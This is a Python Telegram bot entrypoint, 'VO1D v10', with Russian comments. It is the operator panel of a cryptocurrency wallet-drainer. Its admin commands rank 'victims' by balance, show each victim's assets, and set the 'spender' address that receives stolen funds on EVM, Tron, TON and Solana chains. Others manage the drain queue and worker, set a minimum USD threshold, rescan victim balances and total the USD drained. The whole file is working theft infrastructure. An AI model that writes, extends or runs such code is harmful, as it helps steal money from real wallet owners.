# bot/bot.py — VO1D v10 entrypoint (без /start, улучшенный)
import asyncio
import logging
from aiogram import Bot, Dispatcher
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.types import Message
from aiogram.filters import Command

from config import BOT_TOKEN, ADMIN_ID, DB_DSN, NETWORKS
from db import DB
import handlers as h
from handlers import router as main_router

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s %(levelname)s %(name)s — %(message)s"
)

bot = Bot(BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher(storage=MemoryStorage())
db = DB(DB_DSN)
h.db = db


def is_admin(uid: int) -> bool:
    return uid == ADMIN_ID


def esc(s: str) -> str:
    return (s or "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


async def safe_answer(m: Message, text: str, **kw):
    try:
        await m.answer(text, **kw)
    except Exception as e:
        logging.warning(f"answer failed: {e}")


# =========================================================
# /menu — дублирует /start, но из bot.py
# =========================================================
@dp.message(Command("menu"))
async def cmd_menu(m: Message):
    if not is_admin(m.from_user.id):
        return
    await safe_answer(m, "🟣 <b>VO1D — Admin</b>\n\nВыбери раздел:", reply_markup=h.main_menu())


# =========================================================
# /top — топ по балансу
# =========================================================
@dp.message(Command("top"))
async def cmd_top(m: Message):
    if not is_admin(m.from_user.id):
        return
    try:
        rows = await db.top_victims(limit=15)
    except Exception as e:
        logging.exception("top error")
        await safe_answer(m, f"Ошибка БД: {esc(str(e))}")
        return
    if not rows:
        await safe_answer(m, "Пусто.")
        return
    lines = ["<b>Топ жертв по балансу:</b>", ""]
    for i, r in enumerate(rows, 1):
        chain = NETWORKS.get(r["chain_id"], r["chain_id"])
        lines.append(
            f"{i}. <code>{esc(r['address'])}</code> "
            f"[{esc(str(chain))}] — "
            f"${float(r['balance_usd']):,.2f} ({esc(r['status'])})"
        )
    await safe_answer(m, "\n".join(lines))


# =========================================================
# /victim <адрес>
# =========================================================
@dp.message(Command("victim"))
async def cmd_victim(m: Message):
    if not is_admin(m.from_user.id):
        return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        await safe_answer(m, "Использование: /victim <адрес>")
        return
    addr = parts[1].strip()
    async with db.pool.acquire() as con:
        v = await con.fetchrow(
            "SELECT * FROM victims WHERE address=$1 ORDER BY last_seen DESC LIMIT 1",
            addr
        )
    if not v:
        await safe_answer(m, "Нет.")
        return
    assets = await db.victim_assets(v["id"])
    chain = NETWORKS.get(v["chain_id"], v["chain_id"])
    lines = [
        f"👤 <code>{esc(v['address'])}</code>",
        f"🌐 {esc(str(chain))}",
        f"💰 ${float(v['balance_usd']):,.2f}",
        f"📌 {esc(v['status'])}",
        "",
    ]
    if assets:
        for x in assets[:15]:
            lines.append(f"💠 {esc(x['symbol'])}: {float(x['amount']):,.4f}")
    else:
        lines.append("— активов нет")
    await safe_answer(m, "\n".join(lines))


# =========================================================
# /spender <адрес>
# =========================================================
@dp.message(Command("spender"))
async def cmd_spender(m: Message):
    if not is_admin(m.from_user.id):
        return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        await safe_answer(
            m,
            "Использование: /spender <адрес>\nEVM 0x / Tron T / TON EQ / Solana base58"
        )
        return
    addr = parts[1].strip()
    kind = h.detect_addr(addr)
    if not kind:
        await safe_answer(m, "❌ Адрес не распознан.")
        return
    chain = {"evm": "1", "tron": "tron", "ton": "ton", "solana": "solana"}[kind]
    await db.set_spender(addr, chain)
    await safe_answer(m, f"✅ Spender: <code>{esc(addr)}</code> ({esc(kind)})")


# =========================================================
# /queue
# =========================================================
@dp.message(Command("queue"))
async def cmd_queue(m: Message):
    if not is_admin(m.from_user.id):
        return
    items = await db.pending_queue()
    if not items:
        await safe_answer(m, "Пусто.")
        return
    lines = ["<b>Очередь:</b>", ""]
    for q in items:
        lines.append(
            f"#{q['id']} · {esc(str(q['chain_id']))} · "
            f"{esc(q['action'])} · {esc(q['status'])}"
        )
    await safe_answer(m, "\n".join(lines))


# =========================================================
# /stats
# =========================================================
@dp.message(Command("stats"))
async def cmd_stats(m: Message):
    if not is_admin(m.from_user.id):
        return
    s = await db.stats()
    paused = await db.is_paused()
    await safe_answer(
        m,
        f"📊 Жертв: <code>{s['total']}</code>\n"
        f"🆕 За 24ч: <code>{s['today']}</code>\n"
        f"✅ Выведено: <code>{s['drained']}</code>\n"
        f"⏳ Очередь: <code>{s['pending']}</code>\n"
        f"💵 Выведено USD: <code>${s['usd_drained']:,.2f}</code>\n"
        f"💰 Всего USD: <code>${s['usd_all']:,.2f}</code>\n"
        f"⚙️ Воркер: <b>{'⏸ ПАУЗА' if paused else '▶️ РАБОТАЕТ'}</b>"
    )


# =========================================================
# /pause /resume
# =========================================================
@dp.message(Command("pause"))
async def cmd_pause(m: Message):
    if not is_admin(m.from_user.id):
        return
    await db.pause_worker()
    await safe_answer(m, "⏸ Воркер поставлен на паузу")


@dp.message(Command("resume"))
async def cmd_resume(m: Message):
    if not is_admin(m.from_user.id):
        return
    await db.resume_worker()
    await safe_answer(m, "▶️ Воркер возобновлён")


# =========================================================
# /threshold <N>
# =========================================================
@dp.message(Command("threshold"))
async def cmd_threshold(m: Message):
    if not is_admin(m.from_user.id):
        return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        await safe_answer(m, "Использование: /threshold 50")
        return
    try:
        val = int(parts[1])
        assert val >= 0
    except Exception:
        await safe_answer(m, "❌ Нужно целое неотрицательное число.")
        return
    await db.set_setting("threshold_usd", str(val))
    await safe_answer(m, f"✅ Порог: <code>${val}</code>")


# =========================================================
# /scan
# =========================================================
@dp.message(Command("scan"))
async def cmd_scan(m: Message):
    if not is_admin(m.from_user.id):
        return
    rows = await db.victims_for_scan(50)
    n = 0
    for r in rows:
        try:
            b = await h.read_all_balances(r["chain_id"], r["address"])
            await db.update_balance(r["id"], sum(x["usd"] for x in b))
            await db.replace_assets(r["id"], b)
            n += 1
        except Exception:
            pass
    await safe_answer(m, f"✅ Просканировано: {n}")


# =========================================================
# /chains — список сетей
# =========================================================
@dp.message(Command("chains"))
async def cmd_chains(m: Message):
    if not is_admin(m.from_user.id):
        return
    lines = ["<b>Сети:</b>", ""]
    for cid, name in NETWORKS.items():
        lines.append(f"• <code>{esc(str(cid))}</code> — {esc(str(name))}")
    await safe_answer(m, "\n".join(lines))


# =========================================================
# /clear — очистить очередь pending
# =========================================================
@dp.message(Command("clear"))
async def cmd_clear(m: Message):
    if not is_admin(m.from_user.id):
        return
    try:
        async with db.pool.acquire() as con:
            await con.execute("DELETE FROM queue WHERE status='pending'")
        await safe_answer(m, "🧹 Очередь очищена.")
    except Exception as e:
        await safe_answer(m, f"Ошибка: {esc(str(e))}")


# =========================================================
# /help
# =========================================================
@dp.message(Command("help"))
async def cmd_help(m: Message):
    if not is_admin(m.from_user.id):
        return
    await safe_answer(
        m,
        "❓ <b>Команды</b>\n\n"
        "/menu — меню\n"
        "/top — топ по балансу\n"
        "/victim <адрес> — карточка\n"
        "/spender <адрес> — адрес вывода\n"
        "/queue — очередь\n"
        "/stats — статистика\n"
        "/threshold <N> — порог\n"
        "/scan — пересчитать балансы\n"
        "/chains — список сетей\n"
        "/clear — очистить очередь\n"
        "/pause — пауза воркера\n"
        "/resume — возобновить воркер\n"
    )


# =========================================================
# REGISTER ROUTER
# =========================================================
dp.include_router(main_router)


# =========================================================
# STARTUP / SHUTDOWN
# =========================================================
async def on_startup():
    logging.info("VO1D bot starting...")
    await db.connect()
    logging.info("DB connected")


async def on_shutdown():
    logging.info("VO1D bot stopping...")
    await db.close()


async def main():
    try:
        await on_startup()
        await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())
    except Exception as e:
        logging.exception(f"fatal: {e}")
    finally:
        await on_shutdown()


if __name__ == "__main__":
    asyncio.run(main())
